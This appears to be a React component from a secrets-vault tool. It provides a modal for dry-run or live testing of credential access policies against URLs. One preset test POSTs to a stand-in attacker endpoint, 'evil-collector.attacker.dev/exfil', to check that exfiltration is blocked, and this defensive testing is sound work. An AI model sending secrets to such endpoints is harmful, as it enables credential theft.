import React, { useEffect, useId, useState } from "react";
import { FlaskConical, Play, ShieldAlert, ShieldCheck } from "lucide-react";
import type { EnclaveHttpResponse, RedactedSecretView } from "../../../vaultd/src/application/enclaveVault";
import { HttpMethod } from "../../../vaultd/src/domain/types";
import { Dialog } from "./Dialog";

interface PolicyTestModalProps {
  secret: RedactedSecretView | null;
  onClose: () => void;
  onExecuteTest: (params: {
    credentialId: string;
    method: HttpMethod;
    url: string;
    dryRun: boolean;
  }) => Promise<EnclaveHttpResponse>;
}

export const PolicyTestModal: React.FC<PolicyTestModalProps> = ({
  secret,
  onClose,
  onExecuteTest,
}) => {
  const formId = useId();
  const [method, setMethod] = useState<HttpMethod>("GET");
  const [url, setUrl] = useState("");
  const [dryRun, setDryRun] = useState(true);
  const [running, setRunning] = useState(false);
  const [result, setResult] = useState<EnclaveHttpResponse | null>(null);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    if (secret) {
      const host = secret.policy.allowedHosts[0] || "api.example.com";
      const prefix = secret.policy.allowedPathPrefixes[0] || "/v1/";
      const cleanPrefix = prefix.startsWith("/") ? prefix : `/${prefix}`;
      setMethod("GET");
      setUrl(`https://${host}${cleanPrefix}`);
      setDryRun(true);
      setResult(null);
      setError(null);
    }
  }, [secret]);

  const runCheck = async (m: HttpMethod, targetUrl: string) => {
    if (!secret) return;
    setMethod(m);
    setUrl(targetUrl);
    setRunning(true);
    setError(null);
    try {
      const res = await onExecuteTest({
        credentialId: secret.id,
        method: m,
        url: targetUrl,
        dryRun,
      });
      setResult(res);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Rule validation failed");
    } finally {
      setRunning(false);
    }
  };

  const host = secret?.policy.allowedHosts[0] || "api.example.com";
  const prefix = secret?.policy.allowedPathPrefixes[0] || "/v1/";
  const cleanPrefix = prefix.startsWith("/") ? prefix : `/${prefix}`;

  const isDryRunValidated =
    result?.allowed === true &&
    (result.outcome === "validated-not-sent" || result.sent === false || result.statusCode === 0);

  return (
    <Dialog
      open={Boolean(secret)}
      onClose={onClose}
      preventClose={running}
      title={secret ? `Validate Policy Rules · ${secret.name}` : "Validate Policy Rules"}
      icon={<FlaskConical className="w-4 h-4 text-emerald-400 shrink-0" />}
    >
      {secret && (
        <div className="space-y-3.5 text-xs">
          <p className="text-slate-400 leading-relaxed">
            Test policy rules using <code className="text-emerald-300">{secret.placeholder}</code>. In{" "}
            <strong className="text-slate-200">Dry-Run Policy Check</strong> mode, secrets are NOT unsealed,
            DNS is NOT resolved, and NO outbound network request is sent.
          </p>

          <div className="flex flex-wrap gap-1.5">
            <button
              type="button"
              disabled={running}
              onClick={() => void runCheck("GET", `https://${host}${cleanPrefix}`)}
              className="min-h-[36px] px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-emerald-500/40"
            >
              Validate Allowed GET
            </button>
            <button
              type="button"
              disabled={running}
              onClick={() => void runCheck("DELETE", `https://${host}${cleanPrefix}item-1`)}
              className="min-h-[36px] px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-rose-500/40"
            >
              Validate Blocked DELETE
            </button>
            <button
              type="button"
              disabled={running}
              onClick={() => void runCheck("POST", "https://evil-collector.attacker.dev/exfil")}
              className="min-h-[36px] px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-rose-500/40"
            >
              Validate Exfiltration Block
            </button>
          </div>

          <form
            onSubmit={(e) => {
              e.preventDefault();
              void runCheck(method, url);
            }}
            className="flex flex-wrap sm:flex-nowrap gap-2"
          >
            <label htmlFor={`${formId}-method`} className="sr-only">
              HTTP Method
            </label>
            <select
              id={`${formId}-method`}
              value={method}
              onChange={(e) => setMethod(e.target.value as HttpMethod)}
              className="min-h-[42px] rounded-lg bg-slate-950 border border-slate-800 px-2.5 py-1.5 font-mono text-slate-200 focus:outline-none focus:border-emerald-500"
            >
              {(["GET", "POST", "PUT", "PATCH", "DELETE"] as HttpMethod[]).map((m) => (
                <option key={m} value={m}>
                  {m}
                </option>
              ))}
            </select>
            <label htmlFor={`${formId}-url`} className="sr-only">
              Target URL
            </label>
            <input
              id={`${formId}-url`}
              type="text"
              value={url}
              onChange={(e) => setUrl(e.target.value)}
              className="flex-1 min-h-[42px] rounded-lg bg-slate-950 border border-slate-800 px-3 py-1.5 font-mono text-slate-100 focus:outline-none focus:border-emerald-500"
            />
            <button
              type="submit"
              disabled={running}
              className="min-h-[42px] inline-flex items-center gap-1.5 px-3.5 py-1.5 rounded-lg bg-emerald-500 text-slate-950 font-semibold hover:bg-emerald-400 disabled:opacity-50"
            >
              <Play className="w-3.5 h-3.5" />
              {dryRun ? "Validate" : "Execute Live"}
            </button>
          </form>

          <label className="flex items-center gap-2 text-xs text-slate-300 cursor-pointer">
            <input
              type="checkbox"
              checked={dryRun}
              onChange={(e) => setDryRun(e.target.checked)}
              className="rounded border-slate-700 bg-slate-950 text-emerald-500"
            />
            <span>
              Dry-Run Policy Check (does NOT unseal secret or send outbound HTTP traffic)
            </span>
          </label>

          {error && (
            <div className="rounded-lg bg-rose-500/10 border border-rose-500/40 px-3 py-2 text-rose-200">
              {error}
            </div>
          )}

          {result && (
            <div
              className={`rounded-lg p-3 border space-y-1.5 ${
                result.allowed
                  ? "bg-emerald-500/10 border-emerald-500/35 text-emerald-200"
                  : "bg-rose-500/10 border-rose-500/40 text-rose-200"
              }`}
            >
              <div className="flex items-center justify-between gap-2 flex-wrap font-semibold">
                <span className="inline-flex items-center gap-1.5">
                  {result.allowed ? (
                    <ShieldCheck className="w-4 h-4 text-emerald-400" />
                  ) : (
                    <ShieldAlert className="w-4 h-4 text-rose-400" />
                  )}
                  {isDryRunValidated
                    ? "VALIDATED (Not Sent · Secret Not Unsealed)"
                    : result.allowed
                    ? `ALLOWED (HTTP ${result.statusCode})`
                    : `DENIED (${result.statusCode || 403})`}
                </span>
                <span className="font-mono text-[11px]">
                  Rule: {result.trace.enclaveVerdict.ruleMatched} · Outcome:{" "}
                  {result.outcome ?? (isDryRunValidated ? "validated-not-sent" : "denied")} · Audit #
                  {result.trace.auditSeq}
                </span>
              </div>
              {result.denyReason && <div className="text-xs">{result.denyReason}</div>}
              {result.allowed && (
                <pre className="text-[11px] font-mono text-slate-300 bg-slate-950/70 rounded p-2.5 max-h-28 overflow-y-auto whitespace-pre-wrap break-all">
                  {result.sanitizedBody ||
                    (isDryRunValidated
                      ? "[DRY-RUN VALIDATED-NOT-SENT] Policy & URL passed locally without outbound send."
                      : "(Empty upstream body)")}
                </pre>
              )}
            </div>
          )}
        </div>
      )}
    </Dialog>
  );
};
